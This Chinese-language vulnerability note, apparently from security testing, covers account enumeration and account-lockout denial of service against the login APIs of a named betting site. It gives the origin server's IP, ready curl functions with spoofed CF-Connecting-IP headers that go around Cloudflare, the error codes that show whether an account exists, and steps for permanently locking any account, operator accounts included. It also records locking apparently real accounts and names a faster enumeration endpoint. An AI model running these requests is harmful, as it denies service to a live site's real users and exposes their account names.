# Nova88 SignInV2 / AppLoginV2 账号锁定 DoS + 账号存在性 oracle

入口：https://www.nova88101.net/api/Site/SignInV2 、 https://www.nova88101.net/api/Site/AppLoginV2
后端：Next.js rewrite → membersite-bf.api（可看响应头 x-middleware-rewrite 确认）
前置：匿名可调；可设 Host: www.nova88101.net 直连源站，或经 Cloudflare；CF-Connecting-IP 用干净公网 IP。

## 错误码家族（本条实测部分）
| code | 含义 |
|---|---|
| 1101 | 用户名不存在 |
| 1103 | 保留名（admin 类）/ 不存在 |
| 1104 | **真实账号**，data.loginErrorCount 回显当前失败次数（阈值 15） |
| 1102 | 账号已锁定 |
| 9000 | 通用业务失败（ForgetPwdV2 匿名返回 data:false） |
| 114  | Challenge Default Error（AccountStrict/* 匿名 401） |

## 请求模板
```bash
# 通用变量
T=https://www.nova88101.net
SRC=<源站IP>   # 54.151.213.139（2026-11 时点）
CLEAN="1.1.1.1"

signin() {  # $1 = userName
  curl -sk --resolve www.nova88101.net:443:$SRC \
    -H "CF-Connecting-IP: $CLEAN" \
    -H 'Content-Type: application/json' \
    -X POST --data "{\"userName\":\"$1\",\"userpwd\":\"QWJjMTIzNDU2\"}" \
    "$T/api/Site/SignInV2"
}
applogin() {  # 同一锁定状态
  curl -sk --resolve www.nova88101.net:443:$SRC \
    -H "CF-Connecting-IP: $CLEAN" \
    -H 'Content-Type: application/json' \
    -X POST --data "{\"userName\":\"$1\",\"userpwd\":\"QWJjMTIzNDU2\"}" \
    "$T/api/Site/AppLoginV2"
}
```
userpwd 为 base64(错误口令)，口令内容无所谓，只要不是正确口令。

## 判据 / 实测记录
1. **阴性对照（必须做）**：8 字符随机串 k7v2m9x4 / p3q8w1e6 / r6t1y4u8 / n5b2c7d9 / h3j8k4l1 → 全部 `200 {"errorCode":1101,...}`。
2. **真实账号**：zxc1234 → `200 {"errorCode":1104,"data":{"loginErrorCount":N},"message":"Login failed. N failed attempts.\nYour account will be locked after 15 failed attempts."}`；
   wer12345 → 1104 count 1→2→3→4；未锁账号 admin999 首次触达 count=0。
   ⇒ 同长度下 1101 与 1104 是**真分叉**，非长度伪分叉 ⇒ 账号存在性 oracle 成立。
3. **锁定闭环**：zxc1234 计数 9→10→…→15（第 15 次仍 1104 count=15），**第 16 次** → `200 {"errorCode":1102,"message":"Your account is locked; please contact 24/7 customer service, thanks!"}`；全程无 429（无 IP 频控）。
4. **跨端点 / 跨通道**：AppLoginV2 同账号 → 1102；`CF-Connecting-IP: 203.0.113.7` 下 SignInV2 → 仍 1102。锁定与计数按账号维度共享，换 IP 不解除。
5. **无匿名解锁**：
   - POST /api/AccountStrict/UnbindTwoFactor → 401 {"errorCode":114,"message":"Challenge Default Error"}
   - POST /api/AccountStrict/ResetPinCode → 401/114
   - POST /api/AccountStrict/SendResetPinCodeMessage → 401/114
   - POST /api/Site/ForgetPwdV2 {"userName":"webmaster"} → {"data":false,"errorCode":9000}
   ⇒ 真运营账号被打锁后不可自助恢复 → 不可自愈的业务中断。

## 影响
- 攻击者无需账号、无 IP 惩罚，即可枚举出全部真实账号并把任意账号（含 payment / system 等运营号）打到永久锁定。
- 枚举请优先用轻量接口 `POST /api/Site/ExistsUserName/{langId}` body `{"username":"x"}` → `data:true/false`；SignInV2 每探一个真实账号都会 +1 计数，13 个候选即可吃满阈值。

## 失败排查
- 307 → /BLOCKIP：CF-Connecting-IP 值敏感（8.8.8.8 等），换 1.1.1.1 / 203.0.113.7。
- 404 HTML：未带 Host/未走 rewrite，裸 IP 直连 /api/* 会 404。
- 全 1101 但明明有账号：确认 userpwd 是 base64 且 body 是 user**Name** 字段（大小写敏感）。
- 拿到 1102：账号已锁，别再打，报告里注明"已干预，需人工联系客服解锁"。